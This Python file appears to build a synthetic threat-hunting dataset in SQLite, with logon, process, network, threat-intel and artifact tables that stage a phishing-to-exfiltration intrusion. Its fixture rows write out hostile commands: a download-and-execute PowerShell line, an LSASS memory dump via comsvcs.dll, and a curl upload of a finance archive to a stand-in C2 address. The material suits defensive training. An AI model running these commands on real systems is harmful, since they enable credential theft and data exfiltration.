import hashlib
import random
import sqlite3

SCHEMA = {
    "SecurityEvent": ["TimeGenerated", "Computer", "EventID", "Account", "LogonType", "IpAddress"],
    "DeviceProcessEvents": ["Timestamp", "DeviceName", "AccountName", "FileName", "ProcessCommandLine", "InitiatingProcessFileName"],
    "DeviceNetworkEvents": ["Timestamp", "DeviceName", "RemoteIP", "RemotePort", "InitiatingProcessFileName"],
    "ThreatIntel": ["Indicator", "Type", "Source", "Confidence"],
    "CollectedArtifacts": ["Host", "Path", "Sha256", "CollectedBy", "Size"],
}

OSQUERY_VIEWS = {
    "processes": "SELECT DeviceName AS host, FileName AS name, ProcessCommandLine AS cmdline, AccountName AS username, InitiatingProcessFileName AS parent, Timestamp AS start_time FROM DeviceProcessEvents",
    "process_open_sockets": "SELECT DeviceName AS host, InitiatingProcessFileName AS name, RemoteIP AS remote_address, RemotePort AS remote_port, Timestamp AS time FROM DeviceNetworkEvents",
    "logon_sessions": "SELECT Computer AS host, Account AS username, LogonType AS logon_type, IpAddress AS source_ip, TimeGenerated AS time FROM SecurityEvent WHERE EventID = 4624",
}

ARTIFACT_BYTES = {
    "C:/Windows/Prefetch/RUNDLL32.EXE-1A2B3C4D.pf": b"prefetch: rundll32 ran comsvcs.dll at 2026-03-11T09:42:07Z",
    "C:/Windows/Temp/lsass.dmp": b"minidump header; size withheld, synthetic",
    "C:/Users/mira.soto/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt": b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')",
    "C:/Windows/System32/winevt/Logs/Security.evtx": b"evtx chunk: 4624 type 10 from 10.20.4.17 at 2026-03-11T09:51:30Z",
}

HOSTS = ["WKS-0142", "WKS-0187", "WKS-0233", "FILESRV-02", "DC-01", "APP-07"]
USERS = ["mira.soto", "dan.okafor", "lee.whitman", "priya.nair", "svc-backup"]
C2 = "198.51.100.23"


def sha(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


def build() -> sqlite3.Connection:
    rnd = random.Random(7)
    db = sqlite3.connect(":memory:", check_same_thread=False)
    for t, cols in SCHEMA.items():
        db.execute(f"CREATE TABLE {t} ({', '.join(c + ' TEXT' for c in cols)})")
    for _ in range(120):
        host, user = rnd.choice(HOSTS[:3] + HOSTS[5:]), rnd.choice(USERS[:4])
        ts = f"2026-03-11T{rnd.randint(7, 17):02d}:{rnd.randint(0, 59):02d}:{rnd.randint(0, 59):02d}Z"
        db.execute("INSERT INTO SecurityEvent VALUES (?,?,?,?,?,?)", (ts, host, rnd.choice(["4624", "4624", "4634", "4672"]), user, rnd.choice(["2", "3", "10"]), f"10.20.{rnd.randint(1, 9)}.{rnd.randint(2, 200)}"))
        db.execute("INSERT INTO DeviceProcessEvents VALUES (?,?,?,?,?,?)", (ts, host, user, rnd.choice(["chrome.exe", "outlook.exe", "teams.exe", "svchost.exe", "msedge.exe"]), "", "explorer.exe"))
        db.execute("INSERT INTO DeviceNetworkEvents VALUES (?,?,?,?,?)", (ts, host, f"203.0.113.{rnd.randint(2, 200)}", rnd.choice(["443", "443", "80"]), "chrome.exe"))
    story_proc = [
        ("2026-03-11T09:38:12Z", "WKS-0142", "mira.soto", "winword.exe", "winword.exe invoice_0311.docm", "outlook.exe"),
        ("2026-03-11T09:38:40Z", "WKS-0142", "mira.soto", "powershell.exe", "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "winword.exe"),
        ("2026-03-11T09:42:07Z", "WKS-0142", "mira.soto", "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 704 C:\\Windows\\Temp\\lsass.dmp full", "powershell.exe"),
        ("2026-03-11T09:52:03Z", "FILESRV-02", "svc-backup", "7z.exe", "7z.exe a D:\\stage\\q1.7z D:\\finance\\*", "cmd.exe"),
        ("2026-03-11T09:58:44Z", "FILESRV-02", "svc-backup", "curl.exe", f"curl.exe -T D:\\stage\\q1.7z http://{C2}/up", "cmd.exe"),
    ]
    for r in story_proc:
        db.execute("INSERT INTO DeviceProcessEvents VALUES (?,?,?,?,?,?)", r)
    db.execute("INSERT INTO DeviceNetworkEvents VALUES ('2026-03-11T09:38:55Z','WKS-0142',?,'80','powershell.exe')", (C2,))
    db.execute("INSERT INTO DeviceNetworkEvents VALUES ('2026-03-11T09:58:50Z','FILESRV-02',?,'80','curl.exe')", (C2,))
    db.execute("INSERT INTO SecurityEvent VALUES ('2026-03-11T09:51:30Z','FILESRV-02','4624','svc-backup','10','10.20.4.17')")
    db.execute("INSERT INTO SecurityEvent VALUES ('2026-03-11T09:51:02Z','FILESRV-02','4625','svc-backup','10','10.20.4.17')")
    for ind, typ, src, conf in [(C2, "ip", "vendor-feed-a", "high"), ("203.0.113.9", "ip", "vendor-feed-b", "low"), ("invoice_0311.docm", "filename", "vendor-feed-a", "medium")]:
        db.execute("INSERT INTO ThreatIntel VALUES (?,?,?,?)", (ind, typ, src, conf))
    for path, body in ARTIFACT_BYTES.items():
        db.execute("INSERT INTO CollectedArtifacts VALUES (?,?,?,?,?)", ("WKS-0142", path, sha(body), "velociraptor", str(len(body))))
    for name, sql in OSQUERY_VIEWS.items():
        db.execute(f"CREATE VIEW {name} AS {sql}")
    db.commit()
    return db
